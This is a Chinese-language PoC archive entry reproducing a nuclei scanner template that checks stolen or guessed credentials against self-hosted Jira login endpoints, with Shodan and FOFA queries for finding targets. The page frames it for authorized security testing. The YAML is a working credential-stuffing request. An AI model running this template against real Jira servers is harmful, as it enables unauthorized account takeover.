---
title: 'jira-login-check: Jira Login Check'
cve: ''
severity: 高危
type: ''
vendor: atlassian
product: Jira Login Check
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/jira-login-check.yaml
biupoc_url: https://poc.biu.life/ti/lxvBpsSZf0XHoeLEYxKgL-bk6RvvZ11TGY1rXro99LccCp0zV1b9GIVf0sfB570nkvjB6A
references:
- https://projectdiscovery.io/blog/understanding-automating-credential-stuffing-a-comprehensive-guide
- https://github.com/projectdiscovery/nuclei/issues/6620
- https://github.com/projectdiscovery/nuclei/issues/6414
- https://github.com/matryer/xbar-plugins/blob/main/Dev/Jira/jira.1m.sh
---

# jira-login-check: Jira Login Check

> 数据来源：[BiuPoC](https://poc.biu.life/ti/lxvBpsSZf0XHoeLEYxKgL-bk6RvvZ11TGY1rXro99LccCp0zV1b9GIVf0sfB570nkvjB6A) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：高危
- **影响产品**：Jira Login Check
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

Checks for a valid login on self hosted Jira instance.

## PoC

```yaml
id: jira-login-check

info:
  name: Jira Login Check
  author: parthmalhotra,pdresearch
  severity: critical
  description: Checks for a valid login on self hosted Jira instance.
  reference:
    - https://owasp.org/www-community/attacks/Credential_stuffing
  metadata:
    max-request: 1
    shodan-query: http.component:"Atlassian Jira"
    fofa-query: product="JIRA"
  tags: creds-stuffing,login-check,self-hosted,jira,vuln
variables:
  username: "{{username}}"
  password: "{{password}}"

http:
  - raw:
      - |
        POST /rest/gadget/1.0/login HTTP/1.1
        Host: {{Hostname}}
        User-Agent: Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/110.0.0.0 Safari/537.36
        Content-Type: application/x-www-form-urlencoded; charset=UTF-8
        Connection: close

        os_username={{username}}&os_password={{password}}

    extractors:
      - type: dsl
        dsl:
          - username
          - password
    attack: pitchfork

    matchers-condition: and
    matchers:
      - type: word
        part: body
        words:
          - '"loginSucceeded":true'

      - type: status
        status:
          - 200
# digest: 4a0a0047304502202a36fa879dcdb9cc19362c0e60afa58dda466fdbbf434b5125606ec3bc234272022100a0e3c0ce41dcbebb839567ba2a45769f365d578417650fd1014de8110ceef738:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_jira-login-check-jira-login-check.yaml`](../../pocs/2025/2025_jira-login-check-jira-login-check.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/http/credential-stuffing/self-hosted/jira-login-check.yaml
- https://projectdiscovery.io/blog/understanding-automating-credential-stuffing-a-comprehensive-guide
- https://github.com/projectdiscovery/nuclei/issues/6620
- https://github.com/projectdiscovery/nuclei/issues/6414
- https://github.com/matryer/xbar-plugins/blob/main/Dev/Jira/jira.1m.sh
